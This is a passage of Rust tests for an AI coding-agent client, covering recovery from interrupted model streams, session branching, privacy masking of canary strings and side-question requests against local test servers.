    let error = agent::stream::ProviderError::PrematureEof;
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    finish_failed_recovery_turn(&mut state, &store, &tx, &mut handle);
    assert!(handle.is_none());
    assert!(rx.try_recv().is_err());
    assert!(!state.turn_recovery.pending);
    assert!(state
        .turn_recovery
        .view()
        .contains("source save: session is busy"));
    assert!(state
        .turn_recovery
        .notice
        .as_ref()
        .unwrap()
        .contains("No replacement sent"));
    assert_eq!(
        store.load(&source_id.to_string()).unwrap().storage_binding,
        committed
    );
    assert!(!reserve_turn_replacement(&mut state, &error));
}

#[tokio::test]
async fn bug261_branch_failure_keeps_source_revision_writable() {
    let temp = tempfile::tempdir().unwrap();
    let session_root = temp.path().join("sessions");
    let store = session::SessionStore::new(&session_root);
    let mut state = bug257_prepared_recovery_fixture();
    state.cwd = temp.path().to_string_lossy().into_owned();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    let source_id = save_current_session(&mut state, &store).unwrap();
    state.session_writer = Some(store.try_writer_lease(source_id).unwrap());
    let error = agent::stream::ProviderError::PrematureEof;
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    // Commit the failed source normally, then obstruct only the branch worker.
    let completion = state.turn_lifecycle.take_completion().unwrap();
    record_turn_completion_annotation(&mut state, completion);
    save_current_session(&mut state, &store).unwrap();
    let committed = state
        .current_session
        .as_ref()
        .unwrap()
        .storage_binding
        .clone();
    let saved_root = temp.path().join("saved-sessions");
    std::fs::rename(&session_root, &saved_root).unwrap();
    std::fs::write(&session_root, "fixture obstruction").unwrap();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    schedule_turn_replacement(&mut state, &store, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let failure = match rx.recv().await.unwrap() {
        StreamMsg::RecoveryBranchReady(result, _) => (*result).unwrap_err(),
        _ => panic!("expected failed branch"),
    };
    state.turn_recovery.save_failed(&failure);
    assert!(state.turn_recovery.view().contains("branch"));
    assert!(!state.turn_recovery.pending);
    assert_eq!(
        state.current_session.as_ref().unwrap().storage_binding,
        committed
    );
    std::fs::remove_file(&session_root).unwrap();
    std::fs::rename(&saved_root, &session_root).unwrap();
    assert_eq!(
        store.load(&source_id.to_string()).unwrap().storage_binding,
        committed
    );
    save_current_session(&mut state, &store).unwrap();
    assert!(!reserve_turn_replacement(&mut state, &error));
}

#[test]
fn bug261_completed_turn_does_not_launch_pending_continuation_as_branch() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = bug257_prepared_recovery_fixture();
    state.turn_recovery.context.as_mut().unwrap().attempt = 1;
    state.turn_recovery.pending = true;
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    persist_completed_turn(
        &mut state,
        &store,
        false,
        activity::TurnOutcome::Completed,
        &tx,
        &mut handle,
    );
    assert!(handle.is_none());
    assert!(rx.try_recv().is_err());
}

#[tokio::test]
async fn bug257_replacement_preserves_source_and_frozen_request_once() {
    bug257_frozen_replacement_fixture(false).await;
}

#[tokio::test]
async fn privacy_enabled_replacement_inherits_aliases_with_independent_branch_ownership() {
    let temp = tempfile::tempdir().unwrap();
    let workspace = temp.path().join("project");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(workspace.join("real-name.txt"), "hello secret").unwrap();
    let workspace = workspace.canonicalize().unwrap();
    let context = crate::privacy::Context::open(
        temp.path().join("profile"),
        workspace.clone(),
        uuid::Uuid::new_v4(),
        None,
    )
    .unwrap();
    assert!(!context.enabled());
    assert!(!context.filenames_enabled());
    let shown = context
        .project_filename_path(&workspace.join("real-name.txt"))
        .unwrap();
    assert!(shown.ends_with("real-name.txt"), "{shown}");
    assert_eq!(context.mask_known(&shown).unwrap(), shown);
    let text = "secret real-name.txt";
    assert_eq!(context.mask_known(text).unwrap(), text);
    let filter = crate::provider_filter::current();
    let raw = b"secret real-name.txt";
    assert_eq!(filter.prepare_request(raw).unwrap(), raw);
    assert!(filter.admit_outbound(raw).is_ok());
    assert!(!filter.shows_banner());
}

async fn bug257_frozen_replacement_fixture(private: bool) {
    let partial = b"data: {\"choices\":[{\"delta\":{\"content\":\"partial answer\",\"reasoning_content\":\"partial thought\"},\"finish_reason\":null}]}\n\n".to_vec();
    let (base_url, server) = test_provider_sequence(vec![
        ("200 OK", partial),
        ("200 OK", btw_complete_stream("replacement answer")),
    ])
    .await;
    let (mut state, config) = btw_state_and_config(base_url);
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    state.cwd = temp.path().to_string_lossy().into_owned();
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.messages.truncate(1);
    state.messages[0].content = "frozen user request".into();
    state.streaming = None;
    state.pasted_images.clear();
    state.btw = None;
    state.input_queue = Default::default();
    state.turn_lifecycle.reset();
    state.pending_attachment_context = Some("frozen attachment marker".into());
    state.active_profile = runtime::ActiveProfile::Bare;
    let inherited = "INHERITED_PRIVATE_REPLACEMENT_CANARY";
    let parent_privacy = if private {
        state.messages[0].content = format!("frozen user request: {inherited}");
        ensure_session_identity(&mut state);
        save_current_session(&mut state, &store).unwrap();
        let id = state.current_session.as_ref().unwrap().id;
        let writer = store.try_writer_lease(id).unwrap();
        let context = privacy::Context::open(
            store.access_coordinator().scope().into(),
            temp.path().into(),
            id,
            None,
        )
        .unwrap();
        let mut policy = context.policy();
        policy.enabled = true;
        context.save_policy(policy).unwrap();
        context.set_owner(store.clone(), writer.clone());
        context.project_source("private.txt", inherited).unwrap();
        let token = context.mask_known(inherited).unwrap();
        state.session_store = Some(store.clone());
        state.session_writer = Some(writer);
        state.workspace_activity = Some(
            recovery::RecoveryStore::new(store.access_coordinator().scope())
                .try_workspace_activity(&state.workspace.execution_roots())
                .unwrap(),
        );
        state
            .request_store
            .set_privacy_context(Some(context.clone()));
        state.request_store.set_privacy_pending(false);
        Some((context, token))
    } else {
        None
    };
    // Explicit disposable persistence: exercise both durable branches, never real runtime state.
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    start_llm_turn(&mut state, &config, &tx, &mut handle);
    let source_id = state.current_session.as_ref().unwrap().id;
    handle.take().unwrap().await.unwrap();
    let mut failed = None;
    while let Ok(message) = rx.try_recv() {
        match message {
            StreamMsg::RecoveryPrepared(frozen, generation) => {
                capture_recovery_request(&mut state, *frozen, generation)
            }
            StreamMsg::Delta(delta, _) => handle_stream_delta(&mut state, delta),
            StreamMsg::Error { error, .. } => failed = Some(error),
            _ => {}
        }
    }
    let error = failed.expect("partial stream must fail");
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "local", &error);
    assert!(state
        .turn_recovery
        .notice
        .as_ref()
        .unwrap()
        .contains("stream ended early"));
    finish_failed_recovery_turn(&mut state, &store, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let branch = loop {
        match rx.recv().await.unwrap() {
            StreamMsg::RecoveryBranchReady(result, _) => break (*result).unwrap(),
            StreamMsg::RecoveryTurnRetired {
                session_id,
                turn_id,
                warning,
            } => {
                assert_eq!(session_id, Some(source_id));
                assert!(warning.is_none());
                save_current_session(&mut state, &store).unwrap();
                apply_recovery_retirement(&mut state, session_id, turn_id, warning);
            }
            _ => panic!("expected retirement or recovery branch"),
        }
    };
    start_frozen_replacement(&mut state, branch, &store, &tx, &mut handle);
    assert_ne!(state.current_session.as_ref().unwrap().id, source_id);
    assert_eq!(state.messages.len(), 1);
    assert_eq!(
        state.active_attachment_context.as_deref(),
        Some("frozen attachment marker")
    );
    finish_frozen_replacement_binding(&mut state, &tx, &mut rx, &mut handle).await;
    handle.take().unwrap().await.unwrap();
    let requests = tokio::time::timeout(std::time::Duration::from_secs(2), server)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(requests.len(), 2);
    fn body(request: &[u8]) -> serde_json::Value {
        let split = request
            .windows(4)
            .position(|bytes| bytes == b"\r\n\r\n")
            .unwrap()
            + 4;
        serde_json::from_slice(&request[split..]).unwrap()
    }
    assert_eq!(
        body(&requests[0]),
        body(&requests[1]),
        "replacement must not rebuild attachments, tools or prompts"
    );
    let saved = store.load(&source_id.to_string()).unwrap();
    assert!(saved
        .messages
        .iter()
        .any(|message| message.content == "partial answer"));
    assert!(!state
        .messages
        .iter()
        .any(|message| message.content == "partial answer"));
    assert!(!reserve_turn_replacement(
        &mut state,
        &agent::stream::ProviderError::PrematureEof
    ));
    assert_eq!(state.turn_recovery.context.as_ref().unwrap().attempt, 1);
    if let Some((parent, token)) = parent_privacy {
        let child = state.request_store.privacy_context().unwrap();
        let child_id = state.current_session.as_ref().unwrap().id;
        assert_eq!(child.session_id, child_id);
        let writer = state.session_writer.as_ref().unwrap();
        store
            .access_coordinator()
            .validate(writer, child_id)
            .unwrap();
        assert!(store
            .access_coordinator()
            .validate(writer, source_id)
            .is_err());
        assert!(child.enabled());
        assert!(!std::sync::Arc::ptr_eq(&parent, &child));
        assert_eq!(child.mask_known(inherited).unwrap(), token);
        for request in &requests {
            assert!(!String::from_utf8_lossy(request).contains(inherited));
        }
        let parent_reference = store.load(&source_id.to_string()).unwrap().privacy.unwrap();
        let before = store.load(&child_id.to_string()).unwrap().privacy.unwrap();
        assert_eq!(before.session_id, child_id);
        assert_ne!(before.registry_id, parent_reference.registry_id);
        let appended = "CHILD_ONLY_PRIVATE_REPLACEMENT_CANARY";
        child.project_source("branch-only.txt", appended).unwrap();
        child.commit_registry().unwrap();
        let after = store.load(&child_id.to_string()).unwrap().privacy.unwrap();
        assert!(after.entries > before.entries);
        assert_eq!(
            store.load(&source_id.to_string()).unwrap().privacy.as_ref(),
            Some(&parent_reference)
        );
        assert_eq!(parent.mask_known(appended).unwrap(), appended);
        assert_ne!(child.mask_known(appended).unwrap(), appended);
        assert_eq!(child.mask_known(inherited).unwrap(), token);
    }
}

#[tokio::test]
async fn privacy_replacement_binding_rejects_stale_readiness_without_forwarding() {
    let temporary = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temporary.path().join("sessions"));
    let mut state = bug257_prepared_recovery_fixture();
    state.workspace = workspace::WorkspaceContext::discover(temporary.path()).unwrap();
    state.cwd = temporary.path().to_string_lossy().into_owned();
    save_current_session(&mut state, &store).unwrap();
    let source = state.current_session.as_ref().unwrap().clone();
    let branch = store
        .branch(&source, source.messages.len(), 0, "replacement")
        .unwrap();
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    start_frozen_replacement(&mut state, branch, &store, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let StreamMsg::FrozenReplacementReady {
        session_id,
        generation,
        result,
    } = rx.recv().await.unwrap()
    else {
        panic!("expected replacement binding readiness");
    };
    assert!(result.is_ok());
    state.stream_generation = state.stream_generation.wrapping_add(1);
    assert!(!apply_frozen_replacement_ready(
        &mut state,
        session_id,
        generation,
        *result,
        &tx,
        &mut handle
    ));
    assert!(handle.is_none());
    assert!(state.request_store.privacy_pending());
    assert!(state.request_store.privacy_context().is_none());
    assert!(state.session_writer.is_none());
    assert!(rx.try_recv().is_err());
}

#[tokio::test]
async fn privacy_no_session_replacement_keeps_live_receipts_without_persisting_aliases() {
    let temporary = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temporary.path().join("sessions"));
    let mut state = bug257_prepared_recovery_fixture();
    state.workspace = workspace::WorkspaceContext::discover(temporary.path()).unwrap();
    state.cwd = temporary.path().to_string_lossy().into_owned();
    state.run_capabilities.session_persistence = false;
    let source_id = state.current_session.as_ref().unwrap().id;
    let scope = store.access_coordinator().scope().to_path_buf();
    let parent =
        privacy::Context::open(scope.clone(), temporary.path().into(), source_id, None).unwrap();
    parent.allow_ephemeral();
    let mut policy = parent.policy();
    policy.enabled = true;
    parent.save_policy(policy).unwrap();
    let source = "no-session-private-canary";
    let path = temporary.path().join("private.txt");
    std::fs::write(&path, source).unwrap();
    let receipt = parent
        .record_read(path.to_str().unwrap(), source, source, 1, 1, false)
        .unwrap();
    let expected = parent.project_retrieved(source, Some(&receipt)).unwrap();
    state
        .request_store
        .set_privacy_context(Some(parent.clone()));
    state.request_store.set_privacy_pending(false);
    let source_session = state.current_session.as_ref().unwrap();
    let branch = session::branch_in_memory(
        source_session,
        source_session.messages.len(),
        0,
        "replacement",
    )
    .unwrap();
    let child_id = branch.id;
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    start_frozen_replacement(&mut state, branch, &store, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let StreamMsg::FrozenReplacementReady { result, .. } = rx.recv().await.unwrap() else {
        panic!("expected no-session privacy readiness");
    };
    let prepared = (*result).unwrap();
    assert!(prepared.writer.is_none());
    assert_eq!(prepared.privacy.session_id, child_id);
    assert_eq!(
        prepared
            .privacy
            .project_retrieved(source, Some(&receipt))
            .unwrap(),
        expected
    );
    prepared
        .privacy
        .project_source("new.txt", "child-only-private-canary")
        .unwrap();
    prepared.privacy.commit_registry().unwrap();
    assert_eq!(
        parent.mask_known("child-only-private-canary").unwrap(),
        "child-only-private-canary"
    );
    assert!(!scope.join("privacy").join(source_id.to_string()).exists());
    assert!(!scope.join("privacy").join(child_id.to_string()).exists());
    assert!(!temporary.path().join("sessions").exists());
    assert!(state.current_session.as_ref().unwrap().privacy.is_none());
    assert!(state.request_store.privacy_pending());
    assert!(rx.try_recv().is_err());
}

#[test]
fn privacy_replacement_binding_failure_leaves_a_correctable_retry_without_busy_flags() {
    let mut state = bug257_prepared_recovery_fixture();
    let id = state.current_session.as_ref().unwrap().id;
    let generation = state.stream_generation;
    state.request_store.set_privacy_pending(true);
    state.session_access_in_flight = true;
    state.session_load_busy = true;
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    assert!(apply_frozen_replacement_ready(
        &mut state,
        id,
        generation,
        Err("correctable local registry read failure".into()),
        &tx,
        &mut handle
    ));
    assert!(!state.session_access_in_flight);
    assert!(!state.session_load_busy);
    assert!(!state.privacy_binding_in_flight);
    assert!(state.privacy_binding_error.is_none());
    assert!(state.privacy_retry_pending);
    assert!(state.request_store.privacy_pending());
    assert!(handle.is_none());
    assert!(rx.try_recv().is_err());
    prepare_privacy_retry(&mut state).unwrap();
    assert!(state.turn_lifecycle.is_active());
    assert_eq!(state.current_session.as_ref().unwrap().id, id);
    assert_eq!(state.active_turn_start_message_count, Some(0));
}

fn bug257_prepared_recovery_fixture() -> AppState {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "frozen request".into(),
        timestamp: chrono::Utc::now(),
        tool_calls: None,
        thinking: None,
        response_items: Vec::new(),
    });
    ensure_session_identity(&mut state);
    state.active_turn_start_message_count = Some(0);
    state.turn_lifecycle.begin();
    state.turn_recovery.before_submit_effects = true;
    state.turn_recovery.begin(Some(0), state.stream_generation);
    let provider = config::ProviderConfig {
        google: None,
        tool_schema_policy: Default::default(),
        base_url: "http://127.0.0.1:1/v1".into(),
        api_key: String::new(),
        models: vec!["frozen-model".into()],
        protocol: agent::ProviderProtocol::default(),
        prompt_cache_mode: config::PromptCacheMode::Implicit,
        timeout: Default::default(),
    };
    let prepared = request::PreparedModelRequest::new(
        request::RequestKind::MainTurn,
        "frozen-provider",
        "frozen-model",
        agent::AgentClient::build_messages(None, &state.messages, None, &[]).unwrap(),
        Vec::new(),
        Default::default(),
    );
    let client = agent::AgentClient::with_request_store(
        "frozen-provider",
        &provider,
        "frozen-model",
        state.request_store.clone(),
    )
    .with_one_attempt_policy();
    let generation = state.stream_generation;
    capture_recovery_request(
        &mut state,
        turn_recovery::FrozenRequest { client, prepared },
        generation,
    );
    state
}

#[test]
fn bug257_replacement_never_replays_effects_or_stale_generations() {
    let mut state = bug257_prepared_recovery_fixture();
    let error = agent::stream::ProviderError::PrematureEof;
    assert!(
        !reserve_turn_replacement(&mut state, &error),
        "before-submit hook may have effects"
    );
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    state.turn_recovery.effects_started();
    assert!(
        !reserve_turn_replacement(&mut state, &error),
        "tool dispatch may have effects"
    );
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    state.stream_generation += 1;
    assert!(
        !reserve_turn_replacement(&mut state, &error),
        "stale generation cannot recover"
    );
    state.turn_recovery.cancel();
    assert!(state.turn_recovery.context.is_none());
    assert!(!reserve_turn_replacement(&mut state, &error));
}

#[tokio::test]
async fn bug257_network_free_branch_reservation_survives_and_cancellation_stops_delay() {
    let temp = tempfile::tempdir().unwrap();
    let mut state = bug257_prepared_recovery_fixture();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    state.cwd = temp.path().to_string_lossy().into_owned();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let source_id = state.current_session.as_ref().unwrap().id;
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "partial answer".into(),
        thinking: Some("partial thought".into()),
        tool_calls: Vec::new(),
        response_items: Vec::new(),
        last_usage: None,
        usage_handle: usage::UsageHandle::test_handle(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    state.active_attachment_context = Some("attachment snapshot".into());
    state.turn_recovery.context.as_mut().unwrap().attachments =
        state.active_attachment_context.clone();
    let error = agent::stream::ProviderError::PrematureEof;
    assert!(reserve_turn_replacement(&mut state, &error));
    assert!(!reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    finish_failed_recovery_turn(&mut state, &store, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let branch = match rx.recv().await.unwrap() {
        StreamMsg::RecoveryBranchReady(result, _) => (*result).unwrap(),
        _ => panic!("branch missing"),
    };
    let frozen = activate_recovery_branch(&mut state, branch).unwrap();
    assert_eq!(frozen.prepared.provider, "frozen-provider");
    assert_eq!(frozen.prepared.model, "frozen-model");
    assert_eq!(
        state.active_attachment_context.as_deref(),
        Some("attachment snapshot")
    );
    assert_eq!(state.turn_recovery.context.as_ref().unwrap().attempt, 1);
    assert!(!reserve_turn_replacement(&mut state, &error));
    let saved = store.load(&source_id.to_string()).unwrap();
    assert!(saved
        .messages
        .iter()
        .any(|message| message.content == "partial answer"
            && message.thinking.as_deref() == Some("partial thought")));
    assert!(state
        .messages
        .iter()
        .all(|message| message.content != "partial answer"));

    let mut state = bug257_prepared_recovery_fixture();
    state
        .turn_recovery
        .context
        .as_mut()
        .unwrap()
        .effects_started = false;
    assert!(reserve_turn_replacement(&mut state, &error));
    apply_stream_failure(&mut state, "frozen-provider", &error);
    finish_failed_recovery_turn(&mut state, &store, &tx, &mut handle);
    handle.take().unwrap().abort();
    state.turn_recovery.cancel();
    assert!(state.turn_recovery.context.is_none());
    assert!(
        tokio::time::timeout(std::time::Duration::from_millis(20), rx.recv())
            .await
            .is_err()
    );
}

async fn test_provider_sequence(
    responses: Vec<(&'static str, Vec<u8>)>,
) -> (String, tokio::task::JoinHandle<Vec<Vec<u8>>>) {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        let mut requests = Vec::new();
        for (status, body) in responses {
            let (mut stream, _) = listener.accept().await.unwrap();
            requests.push(read_test_http_request(&mut stream).await);
            let headers = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                    body.len()
                );
            stream.write_all(headers.as_bytes()).await.unwrap();
            stream.write_all(&body).await.unwrap();
        }
        requests
    });
    (format!("http://{address}/v1"), server)
}

fn btw_complete_stream(answer: &str) -> Vec<u8> {
    format!(
            "data: {{\"choices\":[{{\"delta\":{{\"content\":{}}},\"finish_reason\":null}}]}}\n\n\
             data: {{\"choices\":[],\"usage\":{{\"prompt_tokens\":13,\"completion_tokens\":4,\"total_tokens\":17}}}}\n\n\
             data: {{\"choices\":[{{\"delta\":{{}},\"finish_reason\":\"stop\"}}]}}\n\n\
             data: [DONE]\n\n",
            serde_json::to_string(answer).unwrap()
        )
        .into_bytes()
}

#[tokio::test]
async fn continuation_transport_recovery_keeps_completed_effects_and_exact_request() {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        let mut requests = Vec::new();
        for index in 0..2 {
            let (mut socket, _) = listener.accept().await.unwrap();
            requests.push(read_test_http_request(&mut socket).await);
            let body = if index == 0 {
                b"data: {\"choices\":[{\"delta\":{},\"finish_reason\":null}]}\n\n".to_vec()
            } else {
                btw_complete_stream("Recovered conclusion")
            };
            let length = if index == 0 {
                body.len() + 9999
            } else {
                body.len()
            };
            socket.write_all(format!("HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {length}\r\nConnection: close\r\n\r\n").as_bytes()).await.unwrap();
            socket.write_all(&body).await.unwrap();
        }
        requests
    });
    let (mut state, config) = btw_state_and_config(format!("http://{address}/v1"));
    state.messages.truncate(1);
    state.active_agent_turn_id = Some(uuid::Uuid::new_v4());
    let owner = state.active_agent_turn_id;
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        thinking: None,
        response_items: Vec::new(),
        timestamp: chrono::Utc::now(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "write-once".into(),
            name: "write_file".into(),
            arguments: r#"{"path":"file.txt","content":"done"}"#.into(),
            status: ToolStatus::Done,
            output: Some("Effect already completed exactly once".into()),
            started_at: None,
        }]),
    });
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        usage_handle: usage::UsageHandle::test_handle(),
        content: String::new(),
        tool_calls: Vec::new(),
        thinking: None,
        last_usage: None,
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    let frozen = turn_recovery::FrozenRequest {
        client: agent::AgentClient::with_request_store(
            "local",
            &config.providers["local"],
            "side-model",
            state.request_store.clone(),
        )
        .with_one_attempt_policy(),
        prepared: request::PreparedModelRequest::new(
            request::RequestKind::ToolContinuation,
            "local",
            "side-model",
            agent::AgentClient::build_messages(None, &state.messages, None, &[]).unwrap(),
            Vec::new(),
            Default::default(),
        ),
    };
    let (tx, mut rx) = mpsc::unbounded_channel();
    let generation = state.stream_generation;
    capture_recovery_request(&mut state, frozen.clone(), generation);
    let (error, _) = forward_turn_attempt(&frozen.client, &frozen.prepared, &tx, generation)
        .await
        .unwrap_err();
    assert!(matches!(error, agent::stream::ProviderError::Transport(_)));
    while rx.try_recv().is_ok() {}
    let request = reserve_continuation_retry(&mut state, &error)
        .expect("empty continuation is safely resumable");
    assert!(reserve_continuation_retry(&mut state, &error).is_none());
    let mut task = None;
    schedule_continuation_retry(&mut state, request, &tx, &mut task);
    task.take().unwrap().await.unwrap();
    let StreamMsg::ContinuationRetryReady(request, _) = rx.recv().await.unwrap() else {
        panic!("retry wakeup missing")
    };
    start_continuation_retry(&mut state, *request, &tx, &mut task);
    task.take().unwrap().await.unwrap();
    let mut finished = false;
    while let Ok(message) = rx.try_recv() {
        match message {
            StreamMsg::Delta(delta, _) => handle_stream_delta(&mut state, delta),
            StreamMsg::Finish(_) => finished = true,
            StreamMsg::Error { error, .. } => panic!("recovery failed: {error}"),
            _ => {}
        }
    }
    assert!(finished);
    assert_eq!(state.active_agent_turn_id, owner);
    assert_eq!(state.messages.len(), 2);
    assert_eq!(
        state.streaming.as_ref().unwrap().content,
        "Recovered conclusion"
    );
    let requests = server.await.unwrap();
    let bodies = requests
        .iter()
        .map(|r| r.split(|b| *b == b'\n').next_back().unwrap())
        .collect::<Vec<_>>();
    assert_eq!(bodies[0], bodies[1]);
    assert_eq!(
        state.messages[1].tool_calls.as_ref().unwrap()[0]
            .output
            .as_deref(),
        Some("Effect already completed exactly once")
    );
}

#[test]
fn continuation_recovery_refuses_partial_output_and_different_owner() {
    let mut state = bug257_prepared_recovery_fixture();
    let mut frozen = state
        .turn_recovery
        .context
        .as_ref()
        .unwrap()
        .frozen
        .as_ref()
        .unwrap()
        .clone();
    frozen.prepared.kind = request::RequestKind::ToolContinuation;
    state.active_agent_turn_id = Some(uuid::Uuid::new_v4());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        thinking: None,
        response_items: Vec::new(),
        timestamp: chrono::Utc::now(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "done".into(),
            name: "write_file".into(),
            arguments: "{}".into(),
            status: ToolStatus::Done,
            output: Some("done".into()),
            started_at: None,
        }]),
    });
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        usage_handle: usage::UsageHandle::test_handle(),
        content: String::new(),
        tool_calls: Vec::new(),
        thinking: None,
        last_usage: None,
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    let generation = state.stream_generation;
    capture_recovery_request(&mut state, frozen, generation);
    let error =
        agent::stream::ProviderError::Transport(agent::stream::ProviderTransportFailure::Request);
    state.streaming.as_mut().unwrap().content = "partial conclusion".into();
    assert!(reserve_continuation_retry(&mut state, &error).is_none());
    state.streaming.as_mut().unwrap().content.clear();
    state.active_agent_turn_id = Some(uuid::Uuid::new_v4());
    assert!(reserve_continuation_retry(&mut state, &error).is_none());
}

fn btw_state_and_config(base_url: String) -> (AppState, CaConfig) {
    let mut config = CaConfig::default_config();
    config.providers = HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url,
            api_key: String::new(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["side-model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "side-model".into();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "side-model".into(),
        display_name: "side-model".into(),
    });
    state.turn_lifecycle.begin();
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "old request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "old answer".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "current submitted prompt".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "UNRESOLVED-TOOL-SUFFIX".into(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "pending".into(),
                name: "read_file".into(),
                arguments: "{}".into(),
                status: ToolStatus::Running,
                output: None,
                started_at: Some(chrono::Utc::now()),
            }]),
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "LIVE-PARTIAL-ANSWER".into(),
        tool_calls: Vec::new(),
        thinking: Some("LIVE-REASONING".into()),
        last_usage: None,
        usage_handle: usage::UsageHandle::test_handle(),
        response_items: Vec::new(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    state.hook_context.push("HOOK-CONTEXT-SENTINEL".into());
    state
        .pasted_images
        .push(crate::image_content::normalize_rgba(1, 1, vec![9, 8, 7, 255]).unwrap());
    state.input_queue.enqueue("QUEUED-DRAFT-SENTINEL");
    tui::input::open_btw(
        &mut state,
        "EPHEMERAL-SIDE-QUESTION".into(),
        "local".into(),
        "side-model".into(),
    );
    (state, config)
}

#[tokio::test]
async fn btw_request_is_tool_free_frozen_ephemeral_and_usage_accounted() {
    let (base_url, captured) =
        btw_one_shot_server("200 OK", btw_complete_stream("EPHEMERAL-SIDE-ANSWER")).await;
    let (mut state, config) = btw_state_and_config(base_url);
    let canonical_before = serde_json::to_string(&state.messages).unwrap();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();

    let handle = start_btw(&mut state, &config, &tx).unwrap();
    loop {
        let message = tokio::time::timeout(std::time::Duration::from_secs(2), rx.recv())
            .await
            .unwrap()
            .unwrap();
        match message {
            StreamMsg::BtwDelta(text, generation) => {
                assert!(apply_btw_stream_update(
                    &mut state,
                    BtwStreamUpdate::Delta(text),
                    generation
                ));
            }
            StreamMsg::BtwFinished(generation) => {
                assert!(apply_btw_stream_update(
                    &mut state,
                    BtwStreamUpdate::Finished,
                    generation
                ));
                break;
            }
            StreamMsg::BtwFailed(error, _) => panic!("unexpected BTW failure: {error}"),
            _ => panic!("unexpected event for BTW task"),
        }
    }
    handle.await.unwrap();
    let snapshot = state.request_store.snapshot().unwrap();
    assert_eq!(snapshot.kind, crate::request::RequestKind::SideQuestion);
    assert_eq!(snapshot.provider, "local");
    assert_eq!(snapshot.model, "side-model");
    let request = String::from_utf8(captured.await.unwrap()).unwrap();
    let body = request.split_once("\r\n\r\n").unwrap().1;
